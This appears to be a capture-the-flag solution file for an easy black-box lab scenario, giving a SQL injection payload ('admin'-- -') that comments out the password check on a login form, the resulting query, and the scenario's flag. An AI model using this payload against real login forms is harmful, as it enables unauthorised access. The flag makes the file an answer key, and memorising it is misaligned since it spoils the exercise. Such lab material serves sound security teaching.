# Scenario 002 — Auth bypass via SQL injection (login form)

**Port:** 8002 · **Difficulty:** easy · **Mode:** black-box

## Exploit
Submit:
```
username = admin'-- -
password = anything
```
Server query:
```sql
SELECT username, role FROM users WHERE username='admin'-- -' AND password='anything'
```
Comment swallows the password check; you log in as `admin` and the dashboard prints the flag.

## Flag
`FLAG{0f65489c9e3d81b306e032c2faf2c38b}`
